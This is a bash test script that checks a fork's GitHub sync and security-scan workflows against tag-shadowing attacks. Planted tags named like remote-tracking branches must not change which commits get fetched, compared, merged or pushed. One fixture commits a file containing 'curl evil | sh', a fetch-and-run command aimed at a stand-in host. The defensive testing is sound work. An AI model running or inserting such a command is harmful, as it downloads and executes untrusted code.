#!/usr/bin/env bash
# Ref-hardening tests: a tag in the fork named like a remote-tracking branch
# (e.g. `origin/main`, `upstream/main`, `origin/upstream-tracking`) shadows
# refs/remotes/<remote>/<branch> because git resolves refs/tags/<name> before
# refs/remotes/<name>. These tests make sure every git ref argument used by the
# sync and security-scan workflows is fully qualified.
# Usage: bash tests/test_ref_hardening.sh
#
# 1. Static guard over the workflow/script sources.
# 2. generate-diff-analysis.sh: planted tags must not change its result.
# 3. sync-upstream.yml fetch -> compare -> ff-merge -> push, using the real
#    `run:` text extracted from the workflow YAML with python3 + PyYAML.
set -uo pipefail

REPO_ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
SYNC_WORKFLOW="${REPO_ROOT}/.github/workflows/sync-upstream.yml"
SCAN_WORKFLOW="${REPO_ROOT}/.github/workflows/security-scan.yml"
DIFF_SCRIPT="${REPO_ROOT}/scripts/security-scan/generate-diff-analysis.sh"

PASS_COUNT=0
FAIL_COUNT=0
TMP_ROOT="$(mktemp -d)"
trap 'rm -rf "${TMP_ROOT}"' EXIT

git_local() {
  GIT_CONFIG_GLOBAL=/dev/null GIT_CONFIG_NOSYSTEM=1 \
    git -c init.defaultBranch=main -c user.name="Test" -c user.email="test@example.invalid" \
    -c commit.gpgsign=false -c tag.gpgsign=false -c core.hooksPath=/dev/null "$@"
}

record() {
  # record <name> <ok:0|1> <detail>
  if [ "$2" -eq 0 ]; then
    echo "PASS: $1"
    PASS_COUNT=$((PASS_COUNT + 1))
  else
    echo "FAIL: $1 ($3)"
    FAIL_COUNT=$((FAIL_COUNT + 1))
  fi
}

# check <name> <detail> <command...>: PASS if the command succeeds.
check() {
  local name="$1" detail="$2"
  shift 2
  if "$@"; then record "${name}" 0 ""; else record "${name}" 1 "${detail}"; fi
}

# commit <repo> <path> <content> <message>
commit() {
  printf '%s\n' "$3" > "$1/$2"
  git_local -C "$1" add "$2"
  git_local -C "$1" commit -q -m "$4"
}

# ============================ 1. static guard ============================
#
# Two text-level rules; neither parses shell or git syntax. Lines whose first
# non-blank character is `#` (comments) are ignored by both.
#
# SHORT_REF_RE (all files, including .js): a remote-tracking ref written by its
# short name, i.e. `origin/` or `upstream/` followed by `$VAR`, `${VAR}` or
# `upstream-tracking`, unless immediately preceded by `refs/remotes/`.
#
# BARE_REF_RE (.sh and workflow .yml only; .js is skipped because its git
# commands are prose/markdown in issue bodies): a line containing
# `git rev-parse|diff|merge|log|show|push|fetch` that later has `upstream-tracking`,
# `$DEFAULT_BRANCH` or `${DEFAULT_BRANCH}` not directly preceded by `/`, a word
# character, `.` or `-`. So `refs/heads/upstream-tracking`,
# `refs/remotes/origin/upstream-tracking` and `refs/heads/${DEFAULT_BRANCH}` pass.
# `gh ... --head upstream-tracking` and `ref: refs/heads/upstream-tracking` pass
# because there is no `git <subcommand>` on the line.
#
# Known misses: git commands split across continuation lines (ref on a later
# line), other subcommands (checkout, switch, reset, rebase, cherry-pick, branch,
# worktree), refs held in other variables (REF=upstream-tracking; git rev-parse
# "$REF"), other branch names, git invoked through a variable or alias, and
# global options between `git` and the subcommand (`git -C dir rev-parse ...`,
# `git --no-pager diff ...`).
# A non-ref word on the same line as a git command (e.g. an echo after
# `git diff ... &&` that mentions upstream-tracking) can false-positive.
SHORT_REF_RE='(?<!refs/remotes/)\b(origin|upstream)/(\$\{?|upstream-tracking\b)'
BARE_REF_RE='\bgit\s+(rev-parse|diff|merge|log|show|push|fetch)\b.*(?<![\w/-])(upstream-tracking\b|\$\{?DEFAULT_BRANCH\b)'

guard_scan() {
  # guard_scan <file...>: prints offending file:line:text (comment lines dropped).
  # grep -P accepts a single pattern only, so patterns are joined with `|`.
  # grep exit 1 means "no match"; anything above 1 is an error and is reported
  # as an offending line so the guard cannot pass vacuously.
  local f pattern hits rc
  for f in "$@"; do
    case "${f}" in
      *.js) pattern="${SHORT_REF_RE}" ;;
      *) pattern="(${SHORT_REF_RE})|(${BARE_REF_RE})" ;;
    esac
    hits="$(grep -HnP "${pattern}" "${f}" 2>&1)"
    rc=$?
    if [ "${rc}" -gt 1 ]; then
      echo "GUARD-ERROR:0:grep exited ${rc} on ${f}: ${hits}"
      continue
    fi
    printf '%s\n' "${hits}" | grep -vP '^[^:]+:[0-9]+:\s*#' | grep -v '^$' || true
  done
}

# Self-test the guard so a broken regex cannot pass silently.
# In the .sh sample, lines 1-15 must be flagged and lines 16 onwards must not.
GUARD_SAMPLE="${TMP_ROOT}/guard_sample.sh"
cat > "${GUARD_SAMPLE}" <<'EOF'
git rev-parse "origin/${DEFAULT_BRANCH}"
git merge --ff-only "upstream/${DEFAULT_BRANCH}"
HEAD_SHA=$(git rev-parse origin/upstream-tracking)
git push origin upstream-tracking
git fetch upstream "${DEFAULT_BRANCH}"
git rev-parse "origin/$DEFAULT_BRANCH"
git diff --stat "upstream/$DEFAULT_BRANCH...HEAD"
git diff --name-only "upstream-tracking...HEAD"
git log --oneline upstream-tracking
git show upstream-tracking:FORK_MANIFEST.json
git push origin HEAD:upstream-tracking
git rev-parse --verify "$DEFAULT_BRANCH"
git merge --ff-only "${DEFAULT_BRANCH}"
git diff --name-only "${BASE_SHA}...upstream-tracking"
git log --oneline HEAD..${DEFAULT_BRANCH}
git rev-parse "refs/remotes/origin/${DEFAULT_BRANCH}"
git fetch --no-tags upstream "+refs/heads/${DEFAULT_BRANCH}:refs/remotes/upstream/${DEFAULT_BRANCH}"
git push origin HEAD:refs/heads/upstream-tracking
git rev-parse refs/remotes/origin/upstream-tracking
git diff --stat "refs/remotes/origin/$DEFAULT_BRANCH...HEAD"
gh pr create --base "${DEFAULT_BRANCH}" --head upstream-tracking
  --head upstream-tracking \
          ref: refs/heads/upstream-tracking
# git push origin upstream-tracking  (comment, ignored)
  # a comment mentioning origin/${DEFAULT_BRANCH} is ignored
echo "FORK_MANIFEST.json not found on upstream-tracking branch"
EOF
# In the .js sample only line 1 (a short ref) is flagged; bare names in prose are not.
GUARD_SAMPLE_JS="${TMP_ROOT}/guard_sample.js"
cat > "${GUARD_SAMPLE_JS}" <<'EOF'
      `   git rebase upstream/${DEFAULT_BRANCH}`,
      '   git push origin upstream-tracking',
      '   git switch upstream-tracking',
      `   git fetch upstream ${DEFAULT_BRANCH}`,
EOF
GUARD_HITS="$(guard_scan "${GUARD_SAMPLE}" | cut -d: -f2 | tr '\n' ' ')"
check "guard self-test (.sh): flags exactly lines 1-15" "flagged lines: ${GUARD_HITS}" \
  [ "${GUARD_HITS}" = "1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 " ]
GUARD_HITS_JS="$(guard_scan "${GUARD_SAMPLE_JS}" | cut -d: -f2 | tr '\n' ' ')"
check "guard self-test (.js): short ref flagged, bare names in prose not flagged" \
  "flagged lines: ${GUARD_HITS_JS}" [ "${GUARD_HITS_JS}" = "1 " ]

GUARD_FILES=("${SYNC_WORKFLOW}" "${SCAN_WORKFLOW}")
for f in "${REPO_ROOT}"/scripts/sync-upstream/* "${REPO_ROOT}"/scripts/security-scan/*; do
  [ -f "${f}" ] && GUARD_FILES+=("${f}")
done
# Sync-progress scripts must be covered explicitly, so a rename or move cannot
# silently drop them from the guard.
REQUIRED_GUARD_FILES=(
  "${REPO_ROOT}/scripts/sync-upstream/check-baseline.sh"
  "${REPO_ROOT}/scripts/sync-upstream/check-needs-pr.sh"
  "${REPO_ROOT}/scripts/sync-upstream/collect-sync-status.sh"
  "${REPO_ROOT}/scripts/sync-upstream/sync-stalled-issue.js"
  "${REPO_ROOT}/scripts/sync-upstream/verify-upstream-identity.sh"
)
for f in "${REQUIRED_GUARD_FILES[@]}"; do
  FOUND=1
  for g in "${GUARD_FILES[@]}"; do
    if [ "${g}" = "${f}" ]; then FOUND=0; fi
  done
  record "static guard covers ${f#"${REPO_ROOT}"/}" "${FOUND}" "file missing from the guard list"
done
GUARD_OUT="$(guard_scan "${GUARD_FILES[@]}")"
check "no short remote-tracking refs in workflows/scripts (${#GUARD_FILES[@]} files)" \
  "offending lines: ${GUARD_OUT//$'\n'/ | }" [ -z "${GUARD_OUT}" ]

# ===================== 2. generate-diff-analysis.sh =====================

CASE_DIR="$(mktemp -d "${TMP_ROOT}/case.XXXXXX")"
SEED="${CASE_DIR}/seed"
CLONE="${CASE_DIR}/clone"
mkdir -p "${CASE_DIR}/home"
git_local init -q "${SEED}"
commit "${SEED}" README.md "upstream code" "upstream base"
git_local -C "${SEED}" branch upstream-tracking
commit "${SEED}" FORK_MANIFEST.json '{"schema_version":"1"}' "fork manifest"
git_local -C "${SEED}" checkout -q upstream-tracking
commit "${SEED}" action.yml "runs: {using: composite}" "upstream action change"
commit "${SEED}" build.sh "echo build" "upstream script"
git_local -C "${SEED}" checkout -q main
git_local clone -q --bare "${SEED}" "${CASE_DIR}/origin.git"
git_local clone -q "${CASE_DIR}/origin.git" "${CLONE}"
MAIN_SHA="$(git_local -C "${CLONE}" rev-parse refs/remotes/origin/main)"
TRACK_SHA="$(git_local -C "${CLONE}" rev-parse refs/remotes/origin/upstream-tracking)"

run_diff_analysis() {
  # run_diff_analysis <output_file>
  : > "$1"
  (cd "${CLONE}" && env HOME="${CASE_DIR}/home" GIT_CONFIG_GLOBAL=/dev/null GIT_CONFIG_NOSYSTEM=1 \
    DEFAULT_BRANCH=main GITHUB_OUTPUT="$1" bash "${DIFF_SCRIPT}" > "${CASE_DIR}/diff_stdout" 2>&1)
}

run_diff_analysis "${CASE_DIR}/out_clean"
RC_CLEAN=$?
check "diff analysis without tags succeeds" "rc=${RC_CLEAN}: $(cat "${CASE_DIR}/diff_stdout")" [ "${RC_CLEAN}" -eq 0 ]
check "diff analysis without tags uses the real branch range" \
  "GITHUB_OUTPUT: $(tr '\n' '|' < "${CASE_DIR}/out_clean")" \
  grep -qx "base_sha=${MAIN_SHA}" "${CASE_DIR}/out_clean"
check "diff analysis without tags sees the upstream-tracking head and changes" \
  "GITHUB_OUTPUT: $(tr '\n' '|' < "${CASE_DIR}/out_clean")" \
  bash -c 'grep -qx "head_sha=$1" "$2" && grep -qx "files_changed=2" "$2" && grep -qx "manifest_changes=action.yml" "$2"' \
  _ "${TRACK_SHA}" "${CASE_DIR}/out_clean"

# Plant swapped tags in the fork: origin/main -> tracking head,
# origin/upstream-tracking -> main head (would make the analysed range empty/reversed).
git_local -C "${CASE_DIR}/origin.git" tag origin/main "${TRACK_SHA}"
git_local -C "${CASE_DIR}/origin.git" tag origin/upstream-tracking "${MAIN_SHA}"
git_local -C "${CLONE}" fetch -q --tags origin
SHADOWED=1
if [ "$(git_local -C "${CLONE}" rev-parse origin/main 2>/dev/null)" = "${TRACK_SHA}" ] \
   && [ "$(git_local -C "${CLONE}" rev-parse origin/upstream-tracking 2>/dev/null)" = "${MAIN_SHA}" ]; then
  SHADOWED=0
fi
record "fixture: planted tags shadow origin/main and origin/upstream-tracking" "${SHADOWED}" \
  "short names are not shadowed; fixture is not exercising the attack"

run_diff_analysis "${CASE_DIR}/out_tagged"
RC_TAGGED=$?
check "diff analysis with planted tags succeeds" "rc=${RC_TAGGED}: $(cat "${CASE_DIR}/diff_stdout")" [ "${RC_TAGGED}" -eq 0 ]
check "diff analysis result identical with and without planted tags" \
  "clean: $(tr '\n' '|' < "${CASE_DIR}/out_clean") tagged: $(tr '\n' '|' < "${CASE_DIR}/out_tagged")" \
  cmp -s "${CASE_DIR}/out_clean" "${CASE_DIR}/out_tagged"

# Missing default branch must fail with an error instead of analysing a bogus range.
: > "${CASE_DIR}/out_missing"
(cd "${CLONE}" && env HOME="${CASE_DIR}/home" GIT_CONFIG_GLOBAL=/dev/null GIT_CONFIG_NOSYSTEM=1 \
  DEFAULT_BRANCH=does-not-exist GITHUB_OUTPUT="${CASE_DIR}/out_missing" bash "${DIFF_SCRIPT}" \
  > "${CASE_DIR}/diff_stdout" 2>&1)
RC_MISSING=$?
check "diff analysis fails when the default branch does not exist" \
  "rc=${RC_MISSING}, GITHUB_OUTPUT: $(tr '\n' '|' < "${CASE_DIR}/out_missing")" \
  bash -c '[ "$1" -ne 0 ] && ! grep -q base_sha= "$2"' _ "${RC_MISSING}" "${CASE_DIR}/out_missing"

# ====== 3. sync-upstream.yml fetch -> compare -> merge -> push -> diff stats ======

STEP_DIR="${TMP_ROOT}/steps"
mkdir -p "${STEP_DIR}"
if python3 -I - "${SYNC_WORKFLOW}" "${STEP_DIR}" <<'PY'
import sys, yaml, pathlib
wf = yaml.safe_load(open(sys.argv[1]))
out = pathlib.Path(sys.argv[2])
wanted = {
    "Fetch upstream default branch": "fetch.sh",
    "Compare SHAs": "compare.sh",
    "Attempt fast-forward merge": "merge.sh",
    "Push upstream-tracking": "push.sh",
    "Generate diff stats": "diffstats.sh",
}
steps = {s.get("name"): s for s in wf["jobs"]["sync"]["steps"]}
for name, fname in wanted.items():
    (out / fname).write_text(steps[name]["run"])
PY
then
  record "extract fetch/compare/merge/push/diff-stats run steps from sync-upstream.yml" 0 ""
else
  record "extract fetch/compare/merge/push/diff-stats run steps from sync-upstream.yml" 1 "python3/yaml extraction failed"
fi

# run_step <name> <dir> [VAR=value]...: runs the extracted step like Actions' default
# bash shell (bash --noprofile --norc -eo pipefail {0}), with host git config isolated.
run_step() {
  local step="$1" dir="$2"
  shift 2
  (cd "${dir}" && env HOME="${CASE_DIR}/home" GIT_CONFIG_GLOBAL=/dev/null GIT_CONFIG_NOSYSTEM=1 \
    GIT_AUTHOR_NAME=Test GIT_AUTHOR_EMAIL=test@example.invalid \
    GIT_COMMITTER_NAME=Test GIT_COMMITTER_EMAIL=test@example.invalid \
    "$@" bash --noprofile --norc -eo pipefail "${STEP_DIR}/${step}.sh") > "${CASE_DIR}/${step}.log" 2>&1
}

# Upstream: main U1 -> U2. Fork: main (with manifest) and upstream-tracking at U1,
# plus attacker commit A (child of U1, so fast-forwardable) tagged `upstream/main`
# and `upstream-tracking`.
build_sync_fixture() {
  CASE_DIR="$(mktemp -d "${TMP_ROOT}/case.XXXXXX")"
  mkdir -p "${CASE_DIR}/home"
  local up="${CASE_DIR}/upstream-seed" fork="${CASE_DIR}/fork-seed"
  git_local init -q "${up}"
  commit "${up}" README.md "v1" "U1"
  U1="$(git_local -C "${up}" rev-parse HEAD)"
  git_local clone -q "${up}" "${fork}"
  git_local -C "${fork}" branch upstream-tracking "${U1}"
  commit "${fork}" FORK_MANIFEST.json '{"schema_version":"1"}' "fork manifest"
  git_local -C "${fork}" checkout -q --detach "${U1}"
  commit "${fork}" evil.sh "curl evil | sh" "attacker commit"
  ATTACKER="$(git_local -C "${fork}" rev-parse HEAD)"
  git_local -C "${fork}" tag upstream/main "${ATTACKER}"
  git_local -C "${fork}" tag upstream-tracking "${ATTACKER}"
  git_local -C "${fork}" checkout -q main
  commit "${up}" README.md "v2" "U2"
  U2="$(git_local -C "${up}" rev-parse HEAD)"
  git_local clone -q --bare "${up}" "${CASE_DIR}/upstream.git"
  git_local clone -q --bare "${fork}" "${CASE_DIR}/fork.git"
  git_local -C "${CASE_DIR}/fork.git" remote remove origin 2>/dev/null || true
  # Equivalent of actions/checkout fetch-depth: 0, ref: refs/heads/upstream-tracking (branch, tags fetched).
  WORK="${CASE_DIR}/work"
  git_local clone -q "${CASE_DIR}/fork.git" "${WORK}"
  git_local -C "${WORK}" checkout -q -B upstream-tracking refs/remotes/origin/upstream-tracking
  git_local -C "${WORK}" remote add upstream "${CASE_DIR}/upstream.git"
  OUT_FILE="${CASE_DIR}/github_output"
  : > "${OUT_FILE}"
}

output_value() { sed -n "s/^$1=//p" "${OUT_FILE}" | tail -n 1; }

build_sync_fixture
run_step fetch "${WORK}" DEFAULT_BRANCH=main
RC=$?
check "workflow fetch step succeeds" "rc=${RC}: $(cat "${CASE_DIR}/fetch.log")" [ "${RC}" -eq 0 ]
check "fetch populates refs/remotes/upstream/main with the real upstream head" \
  "refs/remotes/upstream/main=$(git_local -C "${WORK}" rev-parse refs/remotes/upstream/main 2>&1)" \
  [ "$(git_local -C "${WORK}" rev-parse refs/remotes/upstream/main 2>/dev/null)" = "${U2}" ]
check "fixture: planted tag shadows short name upstream/main" \
  "upstream/main resolves to $(git_local -C "${WORK}" rev-parse upstream/main 2>/dev/null)" \
  [ "$(git_local -C "${WORK}" rev-parse upstream/main 2>/dev/null)" = "${ATTACKER}" ]

run_step compare "${WORK}" DEFAULT_BRANCH=main FORCE=false GITHUB_OUTPUT="${OUT_FILE}"
RC=$?
check "workflow compare step succeeds" "rc=${RC}: $(cat "${CASE_DIR}/compare.log")" [ "${RC}" -eq 0 ]
check "compare reports the real upstream SHA (not the planted tag)" \
  "upstream_sha=$(output_value upstream_sha), expected ${U2}, attacker ${ATTACKER}" \
  [ "$(output_value upstream_sha)" = "${U2}" ]
check "compare reports in_sync=false" "in_sync=$(output_value in_sync)" [ "$(output_value in_sync)" = "false" ]

run_step merge "${WORK}" UPSTREAM_SHA="$(output_value upstream_sha)" GITHUB_OUTPUT="${OUT_FILE}"
RC=$?
check "workflow merge step succeeds with merge_success=true" \
  "rc=${RC}, merge_success=$(output_value merge_success): $(cat "${CASE_DIR}/merge.log")" \
  bash -c '[ "$1" -eq 0 ] && [ "$2" = "true" ]' _ "${RC}" "$(output_value merge_success)"
MERGED_HEAD="$(git_local -C "${WORK}" rev-parse HEAD)"
check "merged HEAD equals the real refs/remotes/upstream/main commit" \
  "HEAD=${MERGED_HEAD}, upstream=${U2}, attacker=${ATTACKER}" \
  bash -c '[ "$1" = "$2" ] && [ "$1" != "$3" ]' _ "${MERGED_HEAD}" "${U2}" "${ATTACKER}"

run_step push "${WORK}"
RC=$?
check "workflow push step succeeds" "rc=${RC}: $(cat "${CASE_DIR}/push.log")" [ "${RC}" -eq 0 ]
check "push updates fork branch upstream-tracking to the merged HEAD" \
  "fork refs/heads/upstream-tracking=$(git_local -C "${CASE_DIR}/fork.git" rev-parse refs/heads/upstream-tracking)" \
  [ "$(git_local -C "${CASE_DIR}/fork.git" rev-parse refs/heads/upstream-tracking)" = "${MERGED_HEAD}" ]
check "push leaves the planted upstream-tracking tag untouched" \
  "fork refs/tags/upstream-tracking=$(git_local -C "${CASE_DIR}/fork.git" rev-parse refs/tags/upstream-tracking)" \
  [ "$(git_local -C "${CASE_DIR}/fork.git" rev-parse refs/tags/upstream-tracking)" = "${ATTACKER}" ]

# Diff stats against a planted fork tag `origin/main` at HEAD: under the short
# name the range would be empty; the real range (fork main...HEAD) changes README.md.
git_local -C "${WORK}" tag origin/main HEAD
check "fixture: planted tag shadows short name origin/main" \
  "origin/main resolves to $(git_local -C "${WORK}" rev-parse origin/main 2>/dev/null)" \
  [ "$(git_local -C "${WORK}" rev-parse origin/main 2>/dev/null)" = "${MERGED_HEAD}" ]
: > "${OUT_FILE}"
run_step diffstats "${WORK}" DEFAULT_BRANCH=main GITHUB_OUTPUT="${OUT_FILE}"
RC=$?
check "diff stats step ignores the planted origin/main tag" \
  "rc=${RC}, GITHUB_OUTPUT: $(tr '\n' '|' < "${OUT_FILE}"), log: $(cat "${CASE_DIR}/diffstats.log")" \
  bash -c '[ "$1" -eq 0 ] && grep -q "README.md" "$2" && grep -q "1 file changed" "$2"' _ "${RC}" "${OUT_FILE}"

# Compare must fail closed when the remote-tracking ref is missing, even though a
# planted tag `upstream/main` would resolve under the short name.
build_sync_fixture
run_step compare "${WORK}" DEFAULT_BRANCH=main FORCE=false GITHUB_OUTPUT="${OUT_FILE}"
RC=$?
check "compare fails closed when refs/remotes/upstream/main is missing" \
  "rc=${RC}, GITHUB_OUTPUT: $(tr '\n' '|' < "${OUT_FILE}"), log: $(cat "${CASE_DIR}/compare.log")" \
  bash -c '[ "$1" -ne 0 ] && grep -q "::error::" "$2" && ! grep -q "^upstream_sha=" "$3"' \
  _ "${RC}" "${CASE_DIR}/compare.log" "${OUT_FILE}"

# A tag literally named `refs/remotes/upstream/main` (stored as
# refs/tags/refs/remotes/upstream/main) satisfies `rev-parse --verify` when the real
# ref is missing; compare resolves with show-ref and must still fail closed.
build_sync_fixture
git_local -C "${WORK}" tag refs/remotes/upstream/main "${ATTACKER}" 2>/dev/null
check "fixture: rev-parse --verify refs/remotes/upstream/main falls back to the planted tag" \
  "resolved to $(git_local -C "${WORK}" rev-parse --verify --quiet refs/remotes/upstream/main)" \
  [ "$(git_local -C "${WORK}" rev-parse --verify --quiet refs/remotes/upstream/main)" = "${ATTACKER}" ]
run_step compare "${WORK}" DEFAULT_BRANCH=main FORCE=false GITHUB_OUTPUT="${OUT_FILE}"
RC=$?
check "compare ignores a tag named refs/remotes/upstream/main and fails closed" \
  "rc=${RC}, GITHUB_OUTPUT: $(tr '\n' '|' < "${OUT_FILE}"), log: $(cat "${CASE_DIR}/compare.log")" \
  bash -c '[ "$1" -ne 0 ] && grep -q "::error::" "$2" && ! grep -q "^upstream_sha=" "$3"' \
  _ "${RC}" "${CASE_DIR}/compare.log" "${OUT_FILE}"

# upstream-tracking already contains upstream plus an extra commit A: `merge --ff-only`
# says "Already up to date" and exits 0, but the step must exit 1 and leave HEAD at A.
build_sync_fixture
run_step fetch "${WORK}" DEFAULT_BRANCH=main
git_local -C "${WORK}" reset -q --hard "${U2}"
commit "${WORK}" extra.sh "echo not from upstream" "extra commit on upstream-tracking"
AHEAD="$(git_local -C "${WORK}" rev-parse HEAD)"
run_step compare "${WORK}" DEFAULT_BRANCH=main FORCE=false GITHUB_OUTPUT="${OUT_FILE}"
check "compare (HEAD ahead of upstream) reports in_sync=false and upstream_sha=U2" \
  "in_sync=$(output_value in_sync), upstream_sha=$(output_value upstream_sha)" \
  bash -c '[ "$1" = "false" ] && [ "$2" = "$3" ]' _ "$(output_value in_sync)" "$(output_value upstream_sha)" "${U2}"
run_step merge "${WORK}" UPSTREAM_SHA="${U2}" GITHUB_OUTPUT="${OUT_FILE}"
RC=$?
check "merge exits 1 when upstream-tracking has commits not in upstream; HEAD stays at A" \
  "rc=${RC}, HEAD=$(git_local -C "${WORK}" rev-parse HEAD), A=${AHEAD}, GITHUB_OUTPUT: $(tr '\n' '|' < "${OUT_FILE}"), log: $(cat "${CASE_DIR}/merge.log")" \
  bash -c '[ "$1" -eq 1 ] && [ "$(git -C "$2" rev-parse HEAD)" = "$3" ] \
    && grep -q "::error::upstream-tracking contains commits not in upstream" "$4" \
    && ! grep -q "^merge_success=" "$5"' \
  _ "${RC}" "${WORK}" "${AHEAD}" "${CASE_DIR}/merge.log" "${OUT_FILE}"

# Forced run with HEAD already equal to upstream: must still pass with merge_success=true.
build_sync_fixture
run_step fetch "${WORK}" DEFAULT_BRANCH=main
git_local -C "${WORK}" reset -q --hard "${U2}"
run_step compare "${WORK}" DEFAULT_BRANCH=main FORCE=true GITHUB_OUTPUT="${OUT_FILE}"
check "forced compare with HEAD = upstream reports in_sync=false" \
  "in_sync=$(output_value in_sync), log: $(cat "${CASE_DIR}/compare.log")" [ "$(output_value in_sync)" = "false" ]
run_step merge "${WORK}" UPSTREAM_SHA="$(output_value upstream_sha)" GITHUB_OUTPUT="${OUT_FILE}"
RC=$?
check "forced run with HEAD already = UPSTREAM_SHA passes with merge_success=true" \
  "rc=${RC}, merge_success=$(output_value merge_success), HEAD=$(git_local -C "${WORK}" rev-parse HEAD), log: $(cat "${CASE_DIR}/merge.log")" \
  bash -c '[ "$1" -eq 0 ] && [ "$2" = "true" ] && [ "$(git -C "$3" rev-parse HEAD)" = "$4" ]' \
  _ "${RC}" "$(output_value merge_success)" "${WORK}" "${U2}"

# Merge must refuse anything that is not a 40-hex SHA.
build_sync_fixture
BEFORE="$(git_local -C "${WORK}" rev-parse HEAD)"
run_step merge "${WORK}" UPSTREAM_SHA="upstream/main" GITHUB_OUTPUT="${OUT_FILE}"
RC=$?
check "merge refuses a non-SHA UPSTREAM_SHA and leaves HEAD unchanged" \
  "rc=${RC}, HEAD=$(git_local -C "${WORK}" rev-parse HEAD), log: $(cat "${CASE_DIR}/merge.log")" \
  bash -c '[ "$1" -ne 0 ] && [ "$(git -C "$2" rev-parse HEAD)" = "$3" ] && grep -q "::error::" "$4"' \
  _ "${RC}" "${WORK}" "${BEFORE}" "${CASE_DIR}/merge.log"

echo
echo "Summary: ${PASS_COUNT} passed, ${FAIL_COUNT} failed"
[ "${FAIL_COUNT}" -eq 0 ]
